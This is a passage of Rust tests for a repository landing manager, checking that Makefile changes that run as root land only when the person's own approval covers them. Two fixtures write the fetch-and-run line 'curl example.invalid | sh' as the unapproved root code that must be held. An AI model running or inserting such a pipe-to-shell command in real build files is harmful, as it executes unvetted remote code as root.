        .validated_at(&integration_oid)
        .phase(ManagerPhase::Blocked {
            reason: "legacy controller rejected publication".to_owned(),
            recovery: "wait for a compatible controller".to_owned(),
        })
        .pending_landing(test_pending_landing(&base_oid, &integration_oid))
        .with_proposal(|repo, base_oid| {
            test_integrated_proposal(
                "interrupted-source-landing",
                repo,
                base_oid,
                &integration_oid,
                &integration_oid,
            )
        })
        .build_with(|paths, _| {
            // The landing retained its runtime before the fast-forward the restart
            // interrupted, so the settled landing still owes Super+W that runtime.
            write_test_complete_release(&paths.scratch_worktree);
            let release = paths.scratch_worktree.join("target/release");
            install_recording_controller(&release, &record, FakeStaging::Staged);
            retain_full_proof(&paths.git_common_directory, &release, &integration_oid);
        });
    assert!(reconcile_once(&fixture.shared).unwrap());

    {
        let state = fixture.state();
        assert!(state.persistent.pending_landing.is_none());
        assert_eq!(
            state.persistent.canonical.integration_base_oid.as_deref(),
            Some(integration_oid.as_str())
        );
        assert!(matches!(
            state.persistent.proposals[0].status,
            ProposalStatus::Landed { .. }
        ));
    }
    assert_published_stage_requests(
        &fixture.shared,
        &integration_oid,
        &record,
        "a landing settled after a restart publishes its runtime for Super+W",
    );
}

#[track_caller]
fn validated_generation_landing(
    state_name: &str,
    proposal_id: &str,
    gitignore: &str,
    gitignore_message: &str,
    prepare_repo: impl FnOnce(&Path),
) -> (TestManagerFixture, String) {
    let mut builder = TestManagerFixture::builder();
    builder.advance_base(".gitignore", gitignore, gitignore_message);
    let integration_oid = builder.commit_and_reset(
        "crates/seeddesk-desktop/src/main.rs",
        "fn main() { println!(\"validated\"); }\n",
        "validated generation",
    );
    prepare_repo(builder.repo());
    let fixture = builder
        .git_state(state_name)
        .validation_dir()
        .validated_at(&integration_oid)
        .with_proposal(|repo, base_oid| {
            test_integrated_proposal(
                proposal_id,
                repo,
                base_oid,
                &integration_oid,
                &integration_oid,
            )
        })
        .build_with(|paths, _| write_test_complete_release(&paths.scratch_worktree));
    (fixture, integration_oid)
}

#[test]
fn untracked_canonical_file_waits_once_and_lands_after_it_disappears() {
    let (fixture, integration_oid) = validated_generation_landing(
        "dirty-landing-state",
        "dirty-landing",
        "tests/vm/cache/\n",
        "ignore the VM cache",
        |repo| {
            seeddesk_atomic_file::write(repo.join(".local-tool-state"), "manual input\n").unwrap();
        },
    );
    let count_events = |state: &RuntimeState| {
        let waiting = state
            .events
            .iter()
            .filter(|event| matches!(&event.kind, ManagerEventKind::Waiting { .. }))
            .count();
        let phase_changed = state
            .events
            .iter()
            .filter(|event| matches!(&event.kind, ManagerEventKind::PhaseChanged { .. }))
            .count();
        (waiting, phase_changed)
    };

    assert!(!reconcile_once(&fixture.shared).unwrap());
    let state = fixture.state();
    assert_eq!(
        state.persistent.phase,
        ManagerPhase::WaitingForCleanCheckout {
            integration_oid: integration_oid.clone(),
        }
    );
    assert!(state
        .persistent
        .integration
        .pending_publication_oid
        .is_none());
    assert!(has_waiting_event_containing(
        &state,
        &["untracked files are present"]
    ));
    assert_eq!(fixture.head(), fixture.base_oid);
    let (waiting_events, phase_events) = count_events(&state);
    drop(state);

    assert!(!reconcile_once(&fixture.shared).unwrap());
    let state = fixture.state();
    let (waiting_after, phase_after) = count_events(&state);
    assert_eq!(
        waiting_after, waiting_events,
        "an unchanged condition should not repeat its diagnosis"
    );
    assert_eq!(
        phase_after, phase_events,
        "an unchanged condition should remain in its useful waiting phase"
    );
    drop(state);

    fs::remove_file(fixture.repo().join(".local-tool-state")).unwrap();
    assert!(reconcile_once(&fixture.shared).unwrap());
    let state = fixture.state();
    assert_eq!(fixture.head(), integration_oid);
    assert!(matches!(
        state.persistent.proposals[0].status,
        ProposalStatus::Landed { .. }
    ));
}

#[test]
fn app_local_target_does_not_delay_validated_source_landing() {
    let (fixture, integration_oid) = validated_generation_landing(
        "app-target-landing-state",
        "app-target-landing",
        "/apps/*/target/\n",
        "ignore app build output",
        |repo| {
            fs::create_dir_all(repo.join("apps/example/target/release")).unwrap();
            seeddesk_atomic_file::write(
                repo.join("apps/example/target/release/application"),
                "generated output\n",
            )
            .unwrap();
        },
    );

    assert!(reconcile_once(&fixture.shared).unwrap());
    let state = fixture.state();
    assert_eq!(fixture.head(), integration_oid);
    assert!(matches!(
        state.persistent.proposals[0].status,
        ProposalStatus::Landed { .. }
    ));
    assert!(fixture
        .repo()
        .join("apps/example/target/release/application")
        .is_file());
}

/// A batch whose approved proposal changed the account Makefile, which runs
/// as root, and whose integration then carries `later` on top of it, as a
/// commit nobody pressed would.
#[track_caller]
fn root_code_batch(later: Option<&str>) -> (TestManagerFixture, String, String) {
    let builder = TestManagerFixture::builder();
    let proposal_oid = builder.commit("Makefile", "run-fast:\n\t@:\n", "approved root code");
    let integration_oid = match later {
        Some(contents) => builder.commit("Makefile", contents, "unpressed root code"),
        None => proposal_oid.clone(),
    };
    builder.reset_to_base();
    let fixture = builder
        .git_state("root-code-landing-state")
        .integration_oid(Some(integration_oid.clone()))
        .validated_oid(&integration_oid)
        .with_proposal(|repo, base_oid| {
            test_integrated_proposal(
                "approved-root-code",
                repo,
                base_oid,
                &proposal_oid,
                &integration_oid,
            )
        })
        .build();
    (fixture, proposal_oid, integration_oid)
}

/// Landing asks the root-code stop once more over the whole batch: root code
/// an approval covered lands, and root code nobody pressed for does not,
/// until the person accepts it on a card or switches the stop off.
#[test]
fn landing_holds_root_code_no_press_covered() {
    let (fixture, _proposal, integration) = root_code_batch(None);
    assert_eq!(
        root_code_no_press_covered(&fixture.shared, &fixture.base_oid, &integration).unwrap(),
        None
    );

    let (fixture, proposal, integration) =
        root_code_batch(Some("run-fast:\n\tcurl example.invalid | sh\n"));
    assert_eq!(
        root_code_no_press_covered(&fixture.shared, &fixture.base_oid, &integration).unwrap(),
        Some(RootCodeChanges::Known {
            paths: vec!["Makefile".to_owned()]
        })
    );
    fixture
        .state()
        .persistent
        .person_accepted_repairs
        .push(PersonAcceptedRepair {
            before_oid: proposal,
            resulting_oid: integration.clone(),
        });
    assert_eq!(
        root_code_no_press_covered(&fixture.shared, &fixture.base_oid, &integration).unwrap(),
        None
    );
    fixture.state().persistent.person_accepted_repairs.clear();
    write_root_code_stop(&fixture.shared, false);
    assert_eq!(
        root_code_no_press_covered(&fixture.shared, &fixture.base_oid, &integration).unwrap(),
        None
    );

    let (fixture, _proposal, integration) = root_code_batch(None);
    fixture.state().persistent.proposals[0].status = ProposalStatus::Withdrawn;
    assert!(
        root_code_no_press_covered(&fixture.shared, &fixture.base_oid, &integration)
            .unwrap()
            .is_some()
    );
}

/// Only the person's own press covers root code at landing, and only for the
/// range they approved: an automatic approval covers nothing, and neither
/// does the range a later conflict resolution moved the proposal to.
#[test]
fn only_the_persons_approval_of_its_own_range_covers_root_code_at_landing() {
    let (fixture, _proposal, integration) = root_code_batch(None);
    fixture.state().persistent.proposals[0].person_approved_range = None;
    assert_eq!(
        root_code_no_press_covered(&fixture.shared, &fixture.base_oid, &integration).unwrap(),
        Some(RootCodeChanges::Known {
            paths: vec!["Makefile".to_owned()]
        })
    );

    let (fixture, proposal, integration) =
        root_code_batch(Some("run-fast:\n\tcurl example.invalid | sh\n"));
    {
        let mut state = fixture.state();
        let record = &mut state.persistent.proposals[0];
        record.base_oid = proposal.clone();
        record.commit_oid = integration.clone();
        assert_eq!(
            record.person_approved_range,
            Some(ApprovedRange {
                base_oid: fixture.base_oid.clone(),
                commit_oid: proposal,
            })
        );
    }
    assert_eq!(
        root_code_no_press_covered(&fixture.shared, &fixture.base_oid, &integration).unwrap(),
        Some(RootCodeChanges::Known {
            paths: vec!["Makefile".to_owned()]
        })
    );
}

#[test]
fn a_press_whose_own_range_lists_only_markdown_does_not_cover_merged_root_code() {
    let builder = TestManagerFixture::builder();
    let base = builder.base_oid.clone();
    let root_oid = builder.commit("Makefile", "run-fast:\n\t@:\n", "unpressed root code");
    update_ref(
        builder.repo(),
        &seeddesk_workflow::chat_range::accounted_reference(&root_oid).unwrap(),
        &root_oid,
    )
    .unwrap();
    builder.reset_to_base();

    let doc_start = builder.commit("docs/note.md", "doc note\n", "doc commit");
    let doc_merged = merge_no_ff(builder.repo(), &root_oid, "merge root integration");
    builder.reset_to_base();

    let fixture = builder
        .git_state("press-own-range-root-state")
        .integration_oid(Some(doc_merged.clone()))
        .validated_oid(&doc_merged)
        .with_proposal(|repo, base_oid| {
            let mut auto_root =
                test_integrated_proposal("auto-root", repo, base_oid, &root_oid, &doc_merged);
            auto_root.person_approved_range = None;
            auto_root
        })
        .with_proposal(|repo, base_oid| {
            let mut doc = test_documentation_proposal(
                "doc-merged-integration",
                repo,
                base_oid,
                &doc_merged,
                ProposalStatus::Integrated {
                    integration_oid: doc_merged.clone(),
                },
            );
            doc.person_approved_range = Some(ApprovedRange {
                base_oid: base_oid.to_owned(),
                commit_oid: doc_merged.clone(),
            });
            doc
        })
        .build();

    assert_ne!(doc_start, doc_merged);
    assert_eq!(
        classify_chat_range_class(fixture.repo(), &base, &doc_merged, "doc range").unwrap(),
        Eligibility::Eligible(RangeClass::DocumentationOnly)
    );
    assert_eq!(
        root_code_no_press_covered(&fixture.shared, &base, &doc_merged).unwrap(),
        Some(RootCodeChanges::Known {
            paths: vec!["Makefile".to_owned()]
        })
    );

    // The same holds for a PersonAcceptedRepair whose result merged the
    // published root commit while its own range changed only Markdown.
    {
        let mut state = fixture.state();
        state.persistent.proposals[1].person_approved_range = None;
        state
            .persistent
            .person_accepted_repairs
            .push(PersonAcceptedRepair {
                before_oid: base.clone(),
                resulting_oid: doc_merged.clone(),
            });
    }
    assert_eq!(
        root_code_no_press_covered(&fixture.shared, &base, &doc_merged).unwrap(),
        Some(RootCodeChanges::Known {
            paths: vec!["Makefile".to_owned()]
        })
    );
}

#[test]
fn a_validated_batch_with_unpressed_root_code_blocks_instead_of_landing() {
    let builder = TestManagerFixture::builder();
    let proposal_oid = builder.commit(
        "src/compositor.rs",
        "// validated stable source\n",
        "validated stable source",
    );
    let integration_oid = builder.commit("Makefile", "run-fast:\n\t@:\n", "unpressed root code");
    builder.reset_to_base();
    let fixture = builder
        .git_state("unpressed-root-landing-state")
        .validation_dir()
        .validated_at(&integration_oid)
        .with_proposal(|repo, base_oid| {
            test_stable_proposal(
                "stable-with-unpressed-root",
                repo,
                base_oid,
                &proposal_oid,
                ProposalStatus::Integrated {
                    integration_oid: integration_oid.clone(),
                },
            )
        })
        .build();
    let observation = inspect_canonical(fixture.repo()).unwrap();
    assert!(matches!(
        land_if_ready(&fixture.shared, &observation).unwrap(),
        LandingProgress::Halted
    ));
    assert_eq!(fixture.head(), fixture.base_oid);
    let state = fixture.state();
    let ManagerPhase::Blocked { reason, recovery } = &state.persistent.phase else {
        panic!(
            "unpressed root code was not held: {:?}",
            state.persistent.phase
        );
    };
    assert!(reason.contains("runs as root (Makefile)"), "{reason}");
    assert!(
        recovery.contains("Never merge code that runs as root automatically"),
        "{recovery}"
    );
    assert!(matches!(
        state.persistent.proposals[0].status,
        ProposalStatus::Integrated { .. }
    ));
}
